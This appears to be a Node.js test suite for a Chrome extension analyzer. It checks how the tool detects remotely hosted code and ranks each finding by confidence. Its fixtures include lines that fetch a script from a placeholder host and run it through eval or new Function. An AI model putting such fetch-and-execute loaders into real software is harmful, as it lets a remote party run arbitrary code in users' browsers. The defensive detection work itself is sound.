import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { resolve } from 'node:path';
import { analyzeExtensionDir } from '@chrome-review/parser';
import { runRules } from '@chrome-review/rules';

/**
 * Dedicated, end-to-end coverage of the remote-hosted-code pipeline. Each
 * test builds a tiny extension on disk, runs the analyzer, and asserts on
 * findings. These tests exist to lock current behavior so that future
 * changes (notably fetch_into_eval_shape) cannot regress the baseline
 * silently.
 */

function makeExt(files) {
  const tmp = mkdtempSync(resolve(tmpdir(), 'cr-rc-'));
  for (const [rel, content] of Object.entries(files)) {
    const abs = resolve(tmp, rel);
    mkdirSync(resolve(abs, '..'), { recursive: true });
    writeFileSync(abs, content);
  }
  return tmp;
}

function analyze(tmp) {
  const { report, extras } = analyzeExtensionDir(tmp);
  const rules = runRules(report, extras.preliminaryRemoteFindings);
  return { report, rules };
}

const baseManifest = (extra = {}) =>
  JSON.stringify(
    {
      manifest_version: 3,
      name: 'rc-test',
      version: '0.0.1',
      background: { service_worker: 'bg.js' },
      ...extra,
    },
    null,
    2,
  );

// ---------- html_remote_script_src ----------

test('html_remote_script_src: <script src=https://...> in popup → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': JSON.stringify(
      {
        manifest_version: 3,
        name: 't',
        version: '0.0.1',
        action: { default_popup: 'popup.html' },
      },
      null,
      2,
    ),
    'popup.html':
      '<!doctype html><html><head><script src="https://cdn.example/a.js"></script></head><body></body></html>',
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'html_remote_script_src');
    assert.ok(f, 'expected html_remote_script_src');
    assert.equal(f.confidence, 'HIGH');
    assert.match(f.snippet ?? '', /https:\/\/cdn\.example\/a\.js/);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('html_remote_script_src: data:/blob:/javascript: scheme → MEDIUM', () => {
  const tmp = makeExt({
    'manifest.json': JSON.stringify(
      {
        manifest_version: 3,
        name: 't',
        version: '0.0.1',
        action: { default_popup: 'popup.html' },
      },
      null,
      2,
    ),
    'popup.html':
      '<!doctype html><html><body><script src="data:text/javascript,alert(1)"></script></body></html>',
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'html_remote_script_src');
    assert.ok(f);
    assert.equal(f.confidence, 'MEDIUM');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- eval_call ----------

test('eval_call: bare eval(localVar) → MEDIUM', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "const code = '1+1';\neval(code);\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'eval_call');
    assert.ok(f);
    assert.equal(f.confidence, 'MEDIUM');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('eval_call: eval("https://...") literal arg → MEDIUM (no fetch dataflow)', () => {
  // Tier rationale : a bare URL-string literal passed to eval
  // does NOT execute remote code — it runs the URL string as JavaScript.
  // HIGH requires a static data-flow link from a network source (fetch,
  // remote import, remote script, remote worker) into the execution sink.
  // URL-literal-into-eval is almost always a bug or dead code; we surface
  // it as MEDIUM with a specific explanation, never HIGH.
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': 'eval("https://example.com/payload.js");\n',
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'eval_call');
    assert.ok(f);
    assert.equal(f.confidence, 'MEDIUM');
    assert.match(
      f.explanation,
      /URL-shaped string literal/i,
      'message must explain why URL-literal eval is not HIGH',
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('eval_call elevated by CSP unsafe-eval → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({
      content_security_policy: { extension_pages: "script-src 'self' 'unsafe-eval'" },
    }),
    'bg.js': "eval('1+1');\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'eval_call');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH', "CSP 'unsafe-eval' should elevate eval_call");
    assert.ok(rules.caveats.some((c) => /unsafe-eval/i.test(c.message)));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('CSP wasm-unsafe-eval does not trigger unsafe-eval caveat or elevation', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({
      content_security_policy: { extension_pages: "script-src 'self' 'wasm-unsafe-eval'" },
    }),
    'bg.js': "eval('1+1');\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'eval_call');
    assert.ok(f);
    assert.equal(
      f.confidence,
      'MEDIUM',
      "CSP 'wasm-unsafe-eval' must not be treated as 'unsafe-eval'",
    );
    assert.equal(
      rules.caveats.some((c) => /unsafe-eval/i.test(c.message)),
      false,
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- function_constructor ----------

test('function_constructor: new Function(localVar) → MEDIUM', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "const s='return 1';\nnew Function(s)();\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'function_constructor');
    assert.ok(f);
    assert.equal(f.confidence, 'MEDIUM');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('function_constructor: bare Function(...) call also detected', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "Function('return 1')();\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'function_constructor');
    assert.ok(f);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- dynamic_import_remote_url ----------

test('dynamic_import_remote_url: literal import("https://...") → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js': "import('https://cdn.example/m.js').then(m => m.default());\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'dynamic_import_remote_url');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('dynamic_import_remote_url: static import "https://..." also detected', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js': "import x from 'https://cdn.example/m.js';\nconsole.log(x);\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'dynamic_import_remote_url');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- dynamic_import_unresolved ----------

test('dynamic_import_unresolved: non-literal specifier → LOW', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js': "const u = 'http://x.com/m.js';\nimport(u);\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'dynamic_import_unresolved');
    assert.ok(f);
    assert.equal(f.confidence, 'LOW');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- remote_worker ----------

test('remote_worker: new Worker("https://...") → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "const w = new Worker('https://cdn.example/w.js');\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'remote_worker');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('remote_worker: importScripts("https://...") → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "importScripts('https://cdn.example/lib.js');\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'remote_worker');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- dedupe + ordering ----------

test('dedupe: identical kind + file + line collapses', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "eval('a');eval('a');\n", // both on line 1
  });
  try {
    const { rules } = analyze(tmp);
    const evals = rules.remoteCodeFindings.filter((x) => x.kind === 'eval_call');
    // Different snippets ('a' vs 'a') would dedupe; same line + same snippet
    // collapses to one.
    assert.equal(evals.length, 1, `expected 1 eval finding after dedupe, got ${evals.length}`);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

// ---------- fetch_into_eval_shape ----------

test('fetch_into_eval_shape: eval(await fetch(...).then(r => r.text())) → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js':
      "async function f() { eval(await fetch('https://x.com/p').then(r => r.text())); }\nf();\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'fetch_into_eval_shape');
    assert.ok(f, 'expected fetch_into_eval_shape');
    assert.equal(f.confidence, 'HIGH');
    // The lower-confidence eval_call must be suppressed.
    assert.equal(
      rules.remoteCodeFindings.filter((x) => x.kind === 'eval_call').length,
      0,
      'eval_call should be suppressed when its snippet is contained in a fetch_into_eval_shape snippet',
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: eval(await (await fetch(url)).text()) → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js': "async function f() { eval(await (await fetch('https://x.com/p')).text()); }\nf();\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'fetch_into_eval_shape');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: fetch(...).then(r => r.text()).then(eval) → HIGH', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "fetch('https://x.com/p').then(r => r.text()).then(eval);\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'fetch_into_eval_shape');
    assert.ok(f);
    assert.equal(f.confidence, 'HIGH');
    assert.match(f.explanation, /chain/i);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: fetch().then().then(t => new Function(t)()) → HIGH and inner Function suppressed', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "fetch('https://x.com/p').then(r => r.text()).then(t => new Function(t)());\n",
  });
  try {
    const { rules } = analyze(tmp);
    const f = rules.remoteCodeFindings.find((x) => x.kind === 'fetch_into_eval_shape');
    assert.ok(f);
    assert.equal(
      rules.remoteCodeFindings.filter((x) => x.kind === 'function_constructor').length,
      0,
      'inner new Function should be suppressed when contained in a fetch_into_eval_shape snippet',
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: globalThis.fetch / window.fetch also detected', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js':
      "async function a() { eval(await globalThis.fetch('https://x').then(r => r.text())); }\n" +
      "async function b() { eval(await self.fetch('https://x').then(r => r.text())); }\n",
  });
  try {
    const { rules } = analyze(tmp);
    const fs = rules.remoteCodeFindings.filter((x) => x.kind === 'fetch_into_eval_shape');
    assert.equal(fs.length, 2, 'both globalThis.fetch and self.fetch should be detected');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: NEGATIVE — bare eval with no fetch in subtree stays as eval_call', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "const code = '1+1';\neval(code);\n",
  });
  try {
    const { rules } = analyze(tmp);
    assert.equal(
      rules.remoteCodeFindings.filter((x) => x.kind === 'fetch_into_eval_shape').length,
      0,
      'must not over-fire — bare eval(localVar) is not fetch_into_eval_shape',
    );
    assert.ok(rules.remoteCodeFindings.some((x) => x.kind === 'eval_call'));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: NEGATIVE — fetch followed by .then(handler-without-eval) does not fire', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "fetch('https://x.com/api').then(r => r.json()).then(d => console.log(d));\n",
  });
  try {
    const { rules } = analyze(tmp);
    assert.equal(
      rules.remoteCodeFindings.filter((x) => x.kind === 'fetch_into_eval_shape').length,
      0,
      'fetch without an eval/Function consumer must not fire',
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('fetch_into_eval_shape: NEGATIVE — eval inside .then receiver chain rooted at non-fetch does not fire', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest(),
    'bg.js': "Promise.resolve('1+1').then(eval);\n",
  });
  try {
    const { rules } = analyze(tmp);
    assert.equal(
      rules.remoteCodeFindings.filter((x) => x.kind === 'fetch_into_eval_shape').length,
      0,
      'Promise.resolve(...).then(eval) is not fetch-rooted',
    );
    assert.ok(
      rules.remoteCodeFindings.some((x) => x.kind === 'eval_call') === false,
      'eval is here a callback reference, not a call site, so eval_call also should not fire',
    );
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('order: HIGH before MEDIUM before LOW', () => {
  const tmp = makeExt({
    'manifest.json': baseManifest({ background: { service_worker: 'bg.js', type: 'module' } }),
    'bg.js':
      "const u='./x';\nimport(u);\n" + // LOW dynamic_import_unresolved
      "eval('x');\n" + // MEDIUM
      "importScripts('https://x.com/a.js');\n", // HIGH
  });
  try {
    const { rules } = analyze(tmp);
    const ranks = { HIGH: 0, MEDIUM: 1, LOW: 2 };
    const findingsRank = rules.remoteCodeFindings.map((f) => ranks[f.confidence]);
    for (let i = 1; i < findingsRank.length; i++) {
      assert.ok(
        findingsRank[i - 1] <= findingsRank[i],
        `findings should be ordered HIGH<MEDIUM<LOW; got ${findingsRank.join(',')}`,
      );
    }
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});
